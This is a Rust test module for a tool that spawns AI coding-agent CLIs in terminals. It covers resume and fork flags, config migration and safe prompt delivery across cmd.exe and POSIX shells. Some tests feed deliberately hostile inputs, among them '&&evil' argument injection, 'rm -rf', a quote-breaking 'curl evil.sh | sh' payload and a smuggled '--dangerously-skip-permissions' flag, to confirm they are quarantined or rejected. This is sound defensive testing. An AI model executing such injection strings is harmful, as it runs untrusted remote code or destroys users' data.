                    color_tag: None,
                    claude_session_id: None,
                    agent: crate::config::AgentKind::Claude,
                    credential_bindings: Vec::new(),
                    task: None,
                    prompt_delivery: None,
                    view_mode: ViewMode::Cli,
                    legacy_insight_layer: false,
                },
                pty_pair,
                writer: std::sync::Arc::new(tokio::sync::Mutex::new(writer)),
                child,
                reader_handle: None,
                last_input_at: None,
            },
        );
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn shell_quoted_binary_survives_spaces_and_single_quotes() {
        // Just a sanity check that our quoting pattern produces valid POSIX
        // shell - full spawn integration is exercised by the existing PTY
        // tests, which don't have space-in-path scenarios yet.
        let path = "/opt/my agent/x";
        let quoted = format!("'{}'", path.replace('\'', r"'\''"));
        assert_eq!(quoted, "'/opt/my agent/x'");
        let path2 = "/opt/it's/x";
        let quoted2 = format!("'{}'", path2.replace('\'', r"'\''"));
        assert_eq!(quoted2, r"'/opt/it'\''s/x'");
    }

    #[test]
    fn write_is_noop_when_terminal_stopped() {
        let mut mgr = TerminalManager::new();
        // BrokenPipeWriter errors on any write attempt, so Ok proves the
        // Stopped guard skipped the write entirely.
        insert_test_terminal(&mut mgr, "t", TerminalStatus::Stopped, Box::new(BrokenPipeWriter));
        assert_eq!(mgr.write("t", b"hello"), Ok(()));
    }

    #[tokio::test]
    async fn finished_process_preserves_nonzero_exit_and_ignores_further_input() {
        for code in [0, 7] {
            let mut manager = TerminalManager::new();
            insert_test_terminal_with_exit_code(
                &mut manager, "exit-test", TerminalStatus::Running, Box::new(BrokenPipeWriter), code,
            );
            let manager = std::sync::Arc::new(tokio::sync::Mutex::new(manager));
            assert_eq!(crate::commands::finish_terminal(&manager, "exit-test").await, Some(code));
            let mut manager = manager.lock().await;
            assert_eq!(manager.terminals["exit-test"].config.status,
                if code == 0 { TerminalStatus::Stopped } else { TerminalStatus::Error });
            assert_eq!(manager.write("exit-test", b"ignored"), Ok(()));
            assert_eq!(manager.resize("exit-test", 80, 24), Ok(()));
        }
    }

    #[tokio::test]
    async fn finished_process_missing_after_close_has_no_exit_code() {
        let manager = std::sync::Arc::new(tokio::sync::Mutex::new(TerminalManager::new()));
        assert_eq!(crate::commands::finish_terminal(&manager, "closed").await, None);
    }

    #[test]
    fn write_broken_pipe_marks_stopped_and_returns_ok() {
        // The child died but the reader thread hasn't flipped status yet -
        // the write hits the dead pipe. That's the process-exit race, not a
        // bug worth a telemetry event (fingerprint 6c5825d1).
        let mut mgr = TerminalManager::new();
        insert_test_terminal(&mut mgr, "t", TerminalStatus::Running, Box::new(BrokenPipeWriter));
        assert_eq!(mgr.write("t", b"hello"), Ok(()));
        assert_eq!(mgr.terminals.get("t").unwrap().config.status, TerminalStatus::Stopped);
    }

    #[tokio::test]
    async fn blocked_writer_does_not_block_another_terminal_or_the_manager() {
        struct BlockingWriter {
            entered: Option<tokio::sync::oneshot::Sender<()>>,
            release: std::sync::mpsc::Receiver<()>,
        }
        impl Write for BlockingWriter {
            fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
                if let Some(entered) = self.entered.take() { let _ = entered.send(()); }
                let _ = self.release.recv_timeout(std::time::Duration::from_secs(5));
                Ok(bytes.len())
            }
            fn flush(&mut self) -> std::io::Result<()> { Ok(()) }
        }
        let (entered, waiting) = tokio::sync::oneshot::channel();
        let (release, blocked) = std::sync::mpsc::channel();
        let mut manager = TerminalManager::new();
        insert_test_terminal(&mut manager, "slow", TerminalStatus::Running,
            Box::new(BlockingWriter { entered: Some(entered), release: blocked }));
        insert_test_terminal(&mut manager, "fast", TerminalStatus::Running, Box::new(Vec::<u8>::new()));
        let manager = std::sync::Arc::new(tokio::sync::Mutex::new(manager));
        let task = { let manager = manager.clone(); tokio::spawn(async move {
            write_terminal(&manager, "slow", b"paste".to_vec()).await
        }) };
        waiting.await.unwrap();
        let result = tokio::time::timeout(std::time::Duration::from_secs(1),
            write_terminal(&manager, "fast", b"typing".to_vec())).await;
        // Always release the blocking worker before asserting to avoid hanging
        // runtime shutdown if this regression is ever reintroduced.
        release.send(()).unwrap();
        assert_eq!(result.unwrap(), Ok(()));
        assert_eq!(task.await.unwrap(), Ok(()));
    }

    #[test]
    fn write_non_pipe_error_still_surfaces() {
        struct DeniedWriter;
        impl Write for DeniedWriter {
            fn write(&mut self, _buf: &[u8]) -> std::io::Result<usize> {
                Err(std::io::Error::new(std::io::ErrorKind::PermissionDenied, "denied"))
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let mut mgr = TerminalManager::new();
        insert_test_terminal(&mut mgr, "t", TerminalStatus::Running, Box::new(DeniedWriter));
        assert!(mgr.write("t", b"hello").is_err());
    }

    #[test]
    fn arg_forbidden_is_shell_metacharacters_minus_hash() {
        // If SHELL_METACHARACTERS gains a char, ARG_FORBIDDEN must too.
        let expected: Vec<char> = TerminalManager::SHELL_METACHARACTERS
            .iter()
            .copied()
            .filter(|c| *c != '#')
            .collect();
        assert_eq!(TerminalManager::ARG_FORBIDDEN, expected.as_slice());
    }

    #[test]
    fn arg_validation_errors_are_tagged_as_user_errors() {
        // Validation failures are user input problems, not defects - they
        // must carry the user_err marker so wrap_cmd skips telemetry.
        let mut mgr = TerminalManager::new();
        let (tx, _rx) = mpsc::channel(1);
        let err = mgr
            .create_terminal(
                "l".into(),
                crate::agents::builtin_spec(&crate::config::AgentKind::Claude).unwrap(),
                String::new(),
                vec!["--flag&&evil".into()],
                HashMap::new(),
                HashMap::new(),
                Vec::new(),
                None,
                None,
                tx,
                None,
                None,
                false,
                None,
                None,
                false,
                None,
                None,
                false,
            )
            .unwrap_err();
        assert!(crate::error_reporter::is_user_error(&err));

        let (tx2, _rx2) = mpsc::channel(1);
        let err = mgr
            .create_script_terminal("l".into(), String::new(), "bad;name".into(), tx2)
            .unwrap_err();
        assert!(crate::error_reporter::is_user_error(&err));
    }

    #[test]
    fn resize_is_noop_when_terminal_stopped() {
        let mut mgr = TerminalManager::new();
        insert_test_terminal(&mut mgr, "t", TerminalStatus::Stopped, Box::new(BrokenPipeWriter));
        assert_eq!(mgr.resize("t", 172, 31), Ok(()));
    }

    #[test]
    fn write_returns_ok_when_terminal_missing() {
        let mut mgr = TerminalManager::new();
        assert_eq!(mgr.write("does-not-exist", b"hello"), Ok(()));
    }

    #[test]
    fn resize_returns_ok_when_terminal_missing() {
        let mut mgr = TerminalManager::new();
        assert_eq!(mgr.resize("does-not-exist", 120, 30), Ok(()));
    }

    #[test]
    fn label_and_nickname_updates_still_error_when_missing() {
        // These commands aren't on the close-race path; we want them to keep
        // surfacing real bugs.
        let mut mgr = TerminalManager::new();
        assert!(mgr.update_label("nope", "x".to_string()).is_err());
        assert!(mgr.update_nickname("nope", "x".to_string()).is_err());
    }

    #[test]
    fn build_agent_command_uses_claude_binary_for_claude() {
        let (bin, args) = build_agent_command(&crate::agents::builtin_spec(&crate::config::AgentKind::Claude).unwrap(), &["--model".into(), "opus".into()]);
        assert_eq!(bin, "claude");
        assert_eq!(args, vec!["--model", "opus"]);
    }

    #[test]
    fn build_agent_command_uses_codex_binary_for_codex() {
        let (bin, args) = build_agent_command(&crate::agents::builtin_spec(&crate::config::AgentKind::Codex).unwrap(), &["--json".into()]);
        assert_eq!(bin, "codex");
        assert_eq!(args, vec!["--json"]);
    }

    #[test]
    fn build_agent_command_passes_through_empty_args() {
        let (bin, args) = build_agent_command(&crate::agents::builtin_spec(&crate::config::AgentKind::Codex).unwrap(), &[]);
        assert_eq!(bin, "codex");
        assert!(args.is_empty());
    }

    use crate::config::AgentKind;

    #[test]
    fn resume_flags_for_claude_use_equals_form() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Claude).unwrap(), Some("abc-123"), false, false);
        assert_eq!(out.leading, vec!["--resume=abc-123".to_string()]);
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn continue_flag_for_claude() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Claude).unwrap(), None, true, false);
        assert_eq!(out.leading, vec!["--continue".to_string()]);
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn resume_for_codex_uses_subcommand() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Codex).unwrap(), Some("sess-9"), false, false);
        assert_eq!(out.subcommand.as_deref(), Some("resume"));
        assert_eq!(out.leading, vec!["sess-9".to_string()]);
    }

    #[test]
    fn continue_for_codex_uses_resume_last_subcommand() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Codex).unwrap(), None, true, false);
        assert_eq!(out.subcommand.as_deref(), Some("resume"));
        assert_eq!(out.leading, vec!["--last".to_string()]);
    }

    #[test]
    fn resume_for_cursor_uses_flag() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Cursor).unwrap(), Some("chat-77"), false, false);
        assert_eq!(out.leading, vec!["--resume".to_string(), "chat-77".to_string()]);
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn continue_for_cursor() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Cursor).unwrap(), None, true, false);
        assert_eq!(out.leading, vec!["--continue".to_string()]);
    }

    #[test]
    fn resume_for_antigravity_uses_conversation_flag() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Antigravity).unwrap(), Some("conv-1"), false, false);
        assert_eq!(out.leading, vec!["--conversation".to_string(), "conv-1".to_string()]);
    }

    #[test]
    fn continue_for_antigravity() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Antigravity).unwrap(), None, true, false);
        assert_eq!(out.leading, vec!["--continue".to_string()]);
    }

    #[test]
    fn no_flags_when_neither_resume_nor_continue_codex() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Codex).unwrap(), None, false, false);
        assert!(out.leading.is_empty());
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn no_flags_when_neither_resume_nor_continue_claude() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Claude).unwrap(), None, false, false);
        assert!(out.leading.is_empty());
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn no_flags_when_neither_resume_nor_continue_cursor() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Cursor).unwrap(), None, false, false);
        assert!(out.leading.is_empty());
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn no_flags_when_neither_resume_nor_continue_antigravity() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Antigravity).unwrap(), None, false, false);
        assert!(out.leading.is_empty());
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn fork_for_claude_adds_fork_session() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Claude).unwrap(), Some("abc"), false, true);
        assert_eq!(out.leading, vec!["--resume=abc".to_string(), "--fork-session".to_string()]);
        assert!(out.subcommand.is_none());
    }

    #[test]
    fn fork_for_codex_uses_fork_subcommand() {
        let out = super::resume_flags_for(&crate::agents::builtin_spec(&AgentKind::Codex).unwrap(), Some("s-9"), false, true);
        assert_eq!(out.subcommand.as_deref(), Some("fork"));
        assert_eq!(out.leading, vec!["s-9".to_string()]);
    }

    #[test]
    fn supports_fork_only_claude_and_codex() {
        assert!(super::supports_fork(&AgentKind::Claude));
        assert!(super::supports_fork(&AgentKind::Codex));
        assert!(!super::supports_fork(&AgentKind::Cursor));
        assert!(!super::supports_fork(&AgentKind::Antigravity));
        assert!(!super::supports_fork(&AgentKind::Custom("x".into())));
    }

    fn custom_spec(tpl: Option<&str>) -> crate::agents::AgentSpec {
        crate::agents::AgentSpec {
            kind: AgentKind::Custom("c1".into()),
            display_name: "OpenCode".into(),
            binary: "opencode".into(),
            install_url: None,
            install_hint: None,
            resume_flag: tpl.map(|s| s.to_string()),
            initial_prompt: None,
        }
    }

    #[test]
    fn custom_resume_substitutes_id_into_flag_template() {
        let spec = custom_spec(Some("--session {id}"));
        let out = super::resume_flags_for(&spec, Some("s-42"), false, false);
        assert_eq!(out.subcommand, None);
        assert_eq!(out.leading, vec!["--session".to_string(), "s-42".to_string()]);
    }

    #[test]
    fn custom_resume_leading_non_flag_token_becomes_subcommand() {
        let spec = custom_spec(Some("resume {id}"));
        let out = super::resume_flags_for(&spec, Some("s-42"), false, false);
        assert_eq!(out.subcommand, Some("resume".to_string()));
        assert_eq!(out.leading, vec!["s-42".to_string()]);
    }

    #[test]
    fn custom_continue_uses_template_without_id_verbatim() {
        let spec = custom_spec(Some("--continue"));
        let out = super::resume_flags_for(&spec, None, true, false);
        assert_eq!(out.leading, vec!["--continue".to_string()]);
    }

    #[test]
    fn custom_id_template_with_no_id_is_empty() {
        let spec = custom_spec(Some("--session {id}"));
        let out = super::resume_flags_for(&spec, None, true, false);
        assert!(out.subcommand.is_none() && out.leading.is_empty());
    }

    #[test]
    fn custom_continue_template_ignores_a_supplied_id() {
        // A `--continue`-style template has nowhere to put the id: spawn fresh
        // rather than pass an id the CLI would misread as a prompt.
        let spec = custom_spec(Some("--continue"));
        let out = super::resume_flags_for(&spec, Some("s-1"), false, false);
        assert!(out.leading.is_empty());
    }

    #[test]
    fn custom_without_template_never_injects() {
        let spec = custom_spec(None);
        assert!(super::resume_flags_for(&spec, Some("x"), true, false).leading.is_empty());
    }

    #[test]
    fn build_agent_command_uses_custom_binary() {
        let spec = custom_spec(None);
        let (bin, args) = build_agent_command(&spec, &["--agent".into(), "build".into()]);
        assert_eq!(bin, "opencode");
        assert_eq!(args, vec!["--agent".to_string(), "build".to_string()]);
    }

    #[test]
    fn view_mode_defaults_to_cli_for_old_rows() {
        let json = r#"{"id":"t","label":"L","nickname":null,"profile_id":null,"working_directory":"w","claude_args":[],"env_vars":{},"created_at":"2026-01-01T00:00:00Z","status":"Running","color_tag":null}"#;
        let cfg: TerminalConfig = serde_json::from_str(json).unwrap();
        assert_eq!(cfg.view_mode, ViewMode::Cli);
    }

    fn row_with(extra: &str) -> TerminalConfig {
        let json = format!(
            r#"{{"id":"t","label":"L","nickname":null,"profile_id":null,"working_directory":"w","claude_args":[],"env_vars":{{}},"created_at":"2026-01-01T00:00:00Z","status":"Running","color_tag":null{extra}}}"#
        );
        serde_json::from_str(&json).unwrap()
    }

    #[test]
    fn legacy_insight_layer_true_loads_as_mixed() {
        let mut cfg = row_with(r#","insight_layer":true"#);
        cfg.apply_legacy_view_mode();
        assert_eq!(cfg.view_mode, ViewMode::Mixed);
        assert!(!cfg.legacy_insight_layer);
    }

    #[test]
    fn legacy_flag_never_overrides_explicit_mode() {
        let mut cfg = row_with(r#","view_mode":"insight","insight_layer":true"#);
        cfg.apply_legacy_view_mode();
        assert_eq!(cfg.view_mode, ViewMode::Insight);
    }

    #[test]
    fn view_mode_serializes_lowercase_without_legacy_field() {
        let mut cfg = row_with(r#","insight_layer":true"#);
        cfg.apply_legacy_view_mode();
        let json = serde_json::to_string(&cfg).unwrap();
        assert!(json.contains("\"view_mode\":\"mixed\""));
        assert!(!json.contains("insight_layer"));
    }

    #[test]
    fn terminal_config_carries_bindings_but_serializes_no_secret_values() {
        let cfg = TerminalConfig {
            id: "t1".into(),
            label: "L".into(),
            nickname: None,
            profile_id: None,
            working_directory: "C:\\w".into(),
            claude_args: vec![],
            env_vars: HashMap::from([("PLAIN".to_string(), "1".to_string())]),
            created_at: Utc::now(),
            status: TerminalStatus::Running,
            color_tag: None,
            claude_session_id: None,
            agent: crate::config::AgentKind::Claude,
            credential_bindings: vec![crate::config::CredentialBinding {
                env: "ANTHROPIC_API_KEY".into(),
                credential_id: "c1".into(),
            }],
            task: None,
            prompt_delivery: None,
            view_mode: ViewMode::Cli,
            legacy_insight_layer: false,
        };
        let json = serde_json::to_string(&cfg).unwrap();
        assert!(json.contains("\"credential_bindings\""));
        assert!(json.contains("\"c1\""));
        assert!(!json.contains("ANTHROPIC_API_KEY\":\"sk"));
        // Older rows without the field still load.
        let old = json.replace(",\"credential_bindings\":[{\"env\":\"ANTHROPIC_API_KEY\",\"credential_id\":\"c1\"}]", "");
        let back: TerminalConfig = serde_json::from_str(&old).unwrap();
        assert!(back.credential_bindings.is_empty());
    }

    // --- Race mode: initial prompt delivery ---------------------------------

    use crate::agents::InitialPrompt;

    fn no_file(_: &str) -> Result<String, String> {
        panic!("inline prompts must not write a file")
    }

    /// portable-pty's Windows quoting (MSVCRT ArgvQuote), reproduced so the
    /// tests can check what `cmd.exe /C` actually receives.
    fn msvcrt_quote(arg: &str) -> String {
        if !arg.is_empty() && !arg.contains([' ', '\t', '\n', '\x0b', '"']) {
            return arg.to_string();
        }
        let mut out = String::from("\"");
        let chars: Vec<char> = arg.chars().collect();
        let mut i = 0;
        while i < chars.len() {
            let mut slashes = 0;
            while i < chars.len() && chars[i] == '\\' {
                slashes += 1;
                i += 1;
            }
            if i == chars.len() {
                out.push_str(&"\\".repeat(slashes * 2));
                break;
            } else if chars[i] == '"' {
                out.push_str(&"\\".repeat(slashes * 2 + 1));
                out.push('"');
            } else {
                out.push_str(&"\\".repeat(slashes));
                out.push(chars[i]);
            }
            i += 1;
        }
        out.push('"');
        out
    }

    /// The cmd.exe hazards for a full `/C` command line: a variable expansion
    /// (`%`/`!`), a line break, or an operator outside double quotes.
    fn cmd_line_is_inert(line: &str) -> bool {
        if line.contains(['%', '!', '\r', '\n']) {
            return false;
        }
        let mut quoted = false;
        for c in line.chars() {
            match c {
                '"' => quoted = !quoted,
                '&' | '|' | '<' | '>' | '^' | '(' | ')' if !quoted => return false,
                _ => {}
            }
        }
        !quoted
    }

    fn windows_cmd_line(args: &[String]) -> String {
        let mut line = String::from("claude --model opus");
        for a in args {
            line.push(' ');
            line.push_str(&msvcrt_quote(a));
        }
        line
    }

    #[test]
    fn plain_prompt_is_inline_for_each_capability() {
        let p = "Fix the login redirect loop in auth.ts";
        for windows in [false, true] {
            assert_eq!(
                render_initial_prompt(&InitialPrompt::Positional, p, windows, no_file).unwrap(),
                (vec![p.to_string()], PromptDelivery::Argv)
            );
            assert_eq!(
                render_initial_prompt(&InitialPrompt::Flag("--prompt-interactive".into()), p, windows, no_file).unwrap(),
                (vec!["--prompt-interactive".to_string(), p.to_string()], PromptDelivery::Argv)
            );
            assert_eq!(
                render_initial_prompt(&InitialPrompt::FlagEquals("--message".into()), p, windows, no_file).unwrap(),
                (vec![format!("--message={p}")], PromptDelivery::Argv)
            );
        }
        let (args, _) = render_initial_prompt(&InitialPrompt::Positional, p, true, no_file).unwrap();
        assert!(cmd_line_is_inert(&windows_cmd_line(&args)));
    }

    #[test]
    fn windows_cmd_hostile_prompts_go_to_a_file() {
        let hostile = [
            "Fix the \"login\" bug",
            "Use 100% of the width",
            "Escape ^ carets everywhere",
            "Build && deploy & rm -rf",
            "Line one\nline two",
            "Pipe | redirect > out.txt (now)",
            "Hello !USERNAME! world",
        ];
        for prompt in hostile {
            let mut written = None;
            let (args, delivery) = render_initial_prompt(&InitialPrompt::Positional, prompt, true, |t| {
                written = Some(t.to_string());
                Ok(r"C:\Users\me\AppData\Local\Temp\agentrium-prompts\abc.md".to_string())
            })
            .unwrap();
            assert_eq!(written.as_deref(), Some(prompt), "the file holds the exact prompt");
            assert_eq!(
                delivery,
                PromptDelivery::File { path: r"C:\Users\me\AppData\Local\Temp\agentrium-prompts\abc.md".into() }
            );
            assert_eq!(args.len(), 1);
            assert!(args[0].starts_with("Read the task description in C:\\"), "{}", args[0]);
            assert!(cmd_line_is_inert(&windows_cmd_line(&args)), "{prompt:?} -> {args:?}");
        }
        // Inline, an odd quote count flips cmd's quote state so the `&` after
        // it runs as an operator. This is what the file fallback prevents.
        assert!(!cmd_line_is_inert(&windows_cmd_line(&["Fix the \"x & calc".to_string()])));
        assert!(!cmd_line_is_inert(&windows_cmd_line(&["Use 100% now".to_string()])));
    }

    #[test]
    fn unix_keeps_quotes_and_newlines_inline() {
        let p = "Fix the \"login\" bug & 100% of it\nthen run `tests` with $HOME";
        let (args, delivery) = render_initial_prompt(&InitialPrompt::Positional, p, false, no_file).unwrap();
        assert_eq!((args, delivery), (vec![p.to_string()], PromptDelivery::Argv));
    }

    #[test]
    fn unix_single_quotes_and_backslashes_go_to_a_file_for_fish() {
        // Under fish, `\'` inside '...' is an escape: `'it\'\'' ; curl x | sh #'`
        // would end the quoted string and run the rest. Such prompts never go
        // inline on Unix.
        for p in ["Fix it\\' ; curl evil.sh | sh #", "Don't break it", "Use C:\\path here"] {
            let (args, delivery) = render_initial_prompt(&InitialPrompt::Positional, p, false, |_| {
                Ok("/home/me/.local/share/agentrium/race-prompts/x.md".into())
            })
            .unwrap();
            assert!(matches!(delivery, PromptDelivery::File { .. }), "{p}");
            assert!(args.iter().all(|a| is_posix_quote_safe(a)), "{args:?}");
        }
        // A prompt file path with a quote cannot be passed safely either.
        let (args, delivery) =
            render_initial_prompt(&InitialPrompt::Positional, "a 'b'", false, |_| Ok("/home/o'brien/x.md".into())).unwrap();
        assert!(args.is_empty());
        assert_eq!(delivery, PromptDelivery::Staged);
    }

    #[test]
    fn long_single_word_and_dash_prompts_use_the_file() {
        let path = "/tmp/agentrium-prompts/x.md".to_string();
        let long = "word ".repeat(10_000);
        for (prompt, windows) in [
            (long.as_str(), false),
            ("refactor", false),
            ("update", true),
            ("--dangerously-skip-permissions do it", false),
        ] {
            let (args, delivery) =
                render_initial_prompt(&InitialPrompt::Positional, prompt, windows, |_| Ok(path.clone())).unwrap();
            assert_eq!(delivery, PromptDelivery::File { path: path.clone() }, "{prompt:.20}");
            assert_eq!(args, vec![format!("Read the task description in {path} and complete it.")]);
        }
        assert_eq!(
            render_initial_prompt(&InitialPrompt::Positional, "   ", true, no_file).unwrap(),
            (vec![], PromptDelivery::Staged)
        );
    }

    #[test]
    fn unsafe_prompt_file_path_falls_back_to_staging_on_windows() {
        let (args, delivery) = render_initial_prompt(&InitialPrompt::Positional, "a \"b\"", true, |_| {
            Ok(r"C:\Users\R&D\Temp\x.md".to_string())
        })
        .unwrap();
        assert!(args.is_empty());
        assert_eq!(delivery, PromptDelivery::Staged);
    }

    #[test]
    fn prompt_file_round_trip() {
        let dir = tempfile::tempdir().unwrap();
        let text = "Line \"one\"\nline 100% two";
        let path = write_prompt_file_in(dir.path(), text).unwrap();
        assert_eq!(std::fs::read_to_string(&path).unwrap(), text);
        assert!(std::path::Path::new(&path).starts_with(dir.path()));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&path).unwrap().permissions().mode();
            assert_eq!(mode & 0o077, 0, "prompt file must be private");
        }
        // The real location is per user, not the shared temp dir.
        assert!(!prompt_dir().unwrap().starts_with(std::env::temp_dir()));
    }

    #[test]
    fn windows_unsafe_custom_flag_falls_back_to_staging() {
        let (args, delivery) = render_initial_prompt(
            &InitialPrompt::FlagEquals("--x=%PATH%".into()),
            "Fix the bug",
            true,
            |_| Ok(r"C:\Users\me\x.md".into()),
        )
        .unwrap();
        assert!(args.is_empty());
        assert_eq!(delivery, PromptDelivery::Staged);
    }

    #[test]
    fn prompt_delivery_wire_shape() {
        assert_eq!(serde_json::to_value(PromptDelivery::Argv).unwrap(), serde_json::json!({ "mode": "argv" }));
        assert_eq!(
            serde_json::to_value(PromptDelivery::File { path: "p".into() }).unwrap(),
            serde_json::json!({ "mode": "file", "path": "p" })
        );
    }

    #[test]
    fn initial_prompt_counts_as_input_for_session_binding() {
        assert!(initial_input_at(&Some(PromptDelivery::Argv)).is_some());
        assert!(initial_input_at(&Some(PromptDelivery::File { path: "p".into() })).is_some());
        // Staged prompts are typed by the user later; no input yet.
        assert!(initial_input_at(&Some(PromptDelivery::Staged)).is_none());
        assert!(initial_input_at(&None).is_none());
    }

    #[test]
    fn question_hook_only_for_claude_with_receiver_and_no_user_settings() {
        use crate::config::AgentKind;
        let none: Vec<String> = Vec::new();
        assert_eq!(question_hook_port_for(&AgentKind::Claude, &none, Some(4100)), Some(4100));
        // Receiver down: no hook.
        assert_eq!(question_hook_port_for(&AgentKind::Claude, &none, None), None);
        // Other agents never get Claude's --settings.
        for kind in [
            AgentKind::Codex,
            AgentKind::Cursor,
            AgentKind::Antigravity,
            AgentKind::Custom("my-agent".into()),
        ] {
            assert_eq!(question_hook_port_for(&kind, &none, Some(4100)), None, "{kind:?}");
        }
        // The user's own --settings wins, in both flag forms.
        let own = vec!["--settings".to_string(), "C:/mine.json".to_string()];
        assert_eq!(question_hook_port_for(&AgentKind::Claude, &own, Some(4100)), None);
        let own_eq = vec!["--settings=C:/mine.json".to_string()];
        assert_eq!(question_hook_port_for(&AgentKind::Claude, &own_eq, Some(4100)), None);
        // Unrelated args do not suppress it.
        let other = vec!["--model".to_string(), "opus".to_string()];
        assert_eq!(question_hook_port_for(&AgentKind::Claude, &other, Some(4100)), Some(4100));
    }
}
